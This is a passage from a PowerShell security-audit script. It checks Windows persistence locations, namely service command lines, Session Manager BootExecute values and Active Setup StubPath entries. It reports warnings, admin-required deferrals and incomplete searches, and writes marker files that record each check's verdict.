        $svExtra.Add("[DEFERRED - ADMIN REQUIRED] Services: $($script:pathDeferred.Count) folder(s) on this account's search path could not be read from this standard-user token: $(Get-CleanText ((@($script:pathDeferred.ToArray()) | Select-Object -First 8) -join '; ')). An audit run as administrator reads them.")
        $svDeferred++
    }
    if (@($me.Conflicts).Count) {
        $svExtra.Add("[WARNING] Service check NOT performed in full -- the machine's environment gives two values for $(Get-CleanText ((@($me.Conflicts) | Select-Object -First 6) -join '; ')): which one Windows fills in for a service is not something this check can tell. The Windows folder is taken from the folder Windows booted from; a service that uses any other of these is named as using a variable the machine does not define unambiguously (T1543.003).")
        $svGap = 'WARNING'
    }
    # A machine value hiding text after a NUL: a finding, not a gap -- the
    # value was read; what it hides is something someone wrote there.
    $envSev = 'OK'
    foreach ($eh in @($me.Hidden)) {
        $el = Get-EnvNulLine -Name ([string]$eh.Name) -Where ([string]$eh.Where) -Cut $eh.Cut -Use ([string]$eh.Use)
        if ($el.Length -gt 0) { $svExtra.Add($el); $envSev = 'WARNING' }
    }
    if ($svExtra.Count) { $svLines = @($svLines | Where-Object { $_ -cnotmatch '^\[OK\] Services: \d+ service\(s\) graded, none raised' -and $_ -cnotmatch '^\[INFO\] Services: no service was found to grade' }) }
    $svLines
    $svExtra.ToArray()
    if ($svc.Sev -ne 'OK' -and @($svc.Hits).Count -gt 0) {
        Write-WhenCaveat
        foreach ($h in @($svc.Hits)) {
            $fp = ''
            if ($h.File) { $fp = Get-OpenPath ([string]$h.File) }
            $w = Get-KeyWhen -Root $svSpec -KeyName ([string]$h.Name) -FilePath $fp
            if ($w) { "  $(Get-CleanText (($svSpec -creplace ':', '') + '\' + [string]$h.Name))" + $w.Substring(1) }
        }
    }
    if (-not (Write-Marker -Name 'cmdline_svc' -Sev $svc.Sev)) { $wrote = $false }
    if (-not (Write-Marker -Name 'cmdline_svc_gap' -Sev $svGap)) { $wrote = $false }
    if (-not (Write-Marker -Name 'cmdline_svc_env' -Sev $envSev)) { $wrote = $false }
    if ($svDeferred -gt 0) { if (-not (Write-Marker -Name 'cmdline_svc_deferred' -Sev ([string]$svDeferred))) { $wrote = $false } }
    if ($wrote) { [void](Write-Marker -Name 'cmdline_svc_done' -Sev 'done') }
    else { "[INFO] A marker file could not be written to $(Get-CleanText $MarkerDir): the audit records the service check as having produced no verdict." }
    exit 0
}

# ---- 1. BootExecute and siblings (T1547.001) -----------------------------
'--- [T1547.001] BootExecute: native programs Session Manager runs before Windows starts ---'
$smKey = if ($CiSessionKey) { $CiSessionKey } else { 'HKLM:\SYSTEM\CurrentControlSet\Control\Session Manager' }
$reads = @{}
foreach ($v in $script:BootValues) { $reads[$v] = Read-RegValueState -KeyPath $smKey -Name $v }
$boot = $null; $fault = ''
try { $boot = Get-BootReport -Reads $reads -Probe $probeLive -DriveKind $driveKindLive -KeyLabel $smKey -SystemRoot $sysRoot }
catch { $boot = $null; $fault = Get-OneLine ([string]$_.Exception.Message) }
if (-not ($boot -is [hashtable])) {
    "[WARNING] BootExecute check NOT performed -- this check failed before it could grade the values ($(Get-CleanText $fault)) (T1547.001)."
    $boot = @{ Lines = @(); Sev = 'OK'; Gap = 'WARNING'; Hits = @() }
}
$boot.Lines
$bootGap = [string]$boot.Gap
if ($script:budgetHit) {
    "[WARNING] BootExecute check NOT performed in full -- this check had looked at $($script:MaxLooks) files and stopped; the entries it could not finish are named above as not read (T1547.001)."
    $bootGap = 'WARNING'
}
if ($boot.Sev -ne 'OK') {
    Write-WhenCaveat
    foreach ($h in @($boot.Hits)) { $w = Get-WhenLine -KeyPath $smKey -FilePath (Get-OpenPath ([string]$h)); if ($w) { "  $(Get-CleanText ([string]$h))" + $w.Substring(1) } }
}
if (-not (Write-Marker -Name 'bootexec' -Sev $boot.Sev)) { $wrote = $false }
if (-not (Write-Marker -Name 'bootexec_gap' -Sev $bootGap)) { $wrote = $false }

# ---- 2. Active Setup (T1547.014) -----------------------------------------
''
"--- [T1547.014] Active Setup: StubPath commands run at each user's next sign-in ---"
$hitBefore = $script:budgetHit
$asRoots = @()
if ($CiActiveSetupRoots.Count) {
    $first = $true
    foreach ($r in $CiActiveSetupRoots) { $asRoots += ,(Read-ActiveSetupRoot -Root $r -Required $first); $first = $false }
} else {
    $asRoots += ,(Read-ActiveSetupRoot -Root 'HKLM:\SOFTWARE\Microsoft\Active Setup\Installed Components' -Required $true)
    $asRoots += ,(Read-ActiveSetupRoot -Root 'HKLM:\SOFTWARE\WOW6432Node\Microsoft\Active Setup\Installed Components' -Required $false)
}
$as = $null; $fault = ''
try { $as = Get-ActiveSetupReport -Roots $asRoots -Probe $probeLive -DriveKind $driveKindLive -Which $whichLive -SystemRoot $sysRoot -SystemDrive $sysDrive }
catch { $as = $null; $fault = Get-OneLine ([string]$_.Exception.Message) }
if (-not ($as -is [hashtable])) {
    $as = @{ Lines = @("[WARNING] Active Setup check NOT performed -- this check failed before it could grade the entries ($(Get-CleanText $fault)) (T1547.014)."); Sev = 'OK'; Gap = 'WARNING'; Hits = @() }
}
$asGap = [string]$as.Gap
$asLines = @($as.Lines)
$extra = New-Object System.Collections.Generic.List[string]
if ($script:pathSkipped.Count) {
    $extra.Add("[WARNING] Active Setup check NOT performed for $($script:pathSkipped.Count) folder(s) on this account's search path: $(Get-CleanText ((@($script:pathSkipped.ToArray()) | Select-Object -First 8) -join '; ')) -- each is reached through a link, is not on a local fixed drive, or could not be read, so this audit did not look inside. Windows would look there for a program that a StubPath names without its folder ($(Get-CleanText ((@($script:namesAsked.ToArray()) | Select-Object -First 8) -join ', '))): look in those folders by hand for a file of that name (T1547.014).")
    $asGap = 'WARNING'
}
if ($script:namesAsked.Count -gt 0 -and $script:pathOdd.Count -gt 0) {
    $extraInfo = "[INFO] $($script:pathOdd.Count) entr(ies) on this account's PATH are not full paths ($(Get-CleanText ((@($script:pathOdd.ToArray()) | Select-Object -First 5) -join '; '))): where they lead depends on the folder Windows starts a command in, which this check does not know. Not searched."
} else { $extraInfo = '' }
if ($script:budgetHit -and -not $hitBefore) {
    $extra.Add("[WARNING] Active Setup check NOT performed in full -- this check had looked at $($script:MaxLooks) files and stopped; the entries it could not finish are named above as not read (T1547.014).")
    $asGap = 'WARNING'
}
$deferLine = ''
if ($script:pathDeferred.Count) {
    $deferLine = "[DEFERRED - ADMIN REQUIRED] Active Setup: $($script:pathDeferred.Count) folder(s) on this account's search path could not be read from this standard-user token: $(Get-CleanText ((@($script:pathDeferred.ToArray()) | Select-Object -First 8) -join '; ')). Windows would look there for a program that a StubPath names without its folder ($(Get-CleanText ((@($script:namesAsked.ToArray()) | Select-Object -First 8) -join ', '))); an audit run as administrator reads those folders."
}
# The closing all-clear is the report's when nothing was raised; with a gap
# or a deferral found here it would be said over an incomplete search, so it
# is dropped.
if ($extra.Count -or $deferLine.Length -gt 0) { $asLines = @($asLines | Where-Object { $_ -cnotmatch '^\[OK\] Active Setup: \d+ StubPath command\(s\) graded, none raised' -and $_ -cnotmatch '^\[INFO\] Active Setup: no StubPath command was found' }) }
$asLines
if ($extraInfo.Length -gt 0) { $extraInfo }
$extra.ToArray()
if ($deferLine.Length -gt 0) { $deferLine }
if ($as.Sev -ne 'OK') {
    Write-WhenCaveat
    foreach ($h in @($as.Hits)) {
        $fp = ''
        if ($h.File) { $fp = Get-OpenPath ([string]$h.File) }
        $w = Get-KeyWhen -Root ([string]$h.Root) -KeyName ([string]$h.KeyName) -FilePath $fp
        if ($w) { "  $(Get-CleanText ([string]$h.Key))" + $w.Substring(1) }
    }
}
if (-not (Write-Marker -Name 'activesetup' -Sev $as.Sev)) { $wrote = $false }
if (-not (Write-Marker -Name 'activesetup_gap' -Sev $asGap)) { $wrote = $false }
# How many checks were deferred (the bats add it to their count of deferrals).
if ($script:pathDeferred.Count) { if (-not (Write-Marker -Name 'activesetup_deferred' -Sev '1')) { $wrote = $false } }
# Written last, and only when every marker above was: the caller raises
# "produced no verdict" when it is absent, and a verdict that could not be
# handed over is no verdict.
if ($wrote) { [void](Write-Marker -Name 'bootas_done' -Sev 'done') }
else { "[INFO] A marker file could not be written to $(Get-CleanText $MarkerDir): the audit records this check as having produced no verdict." }
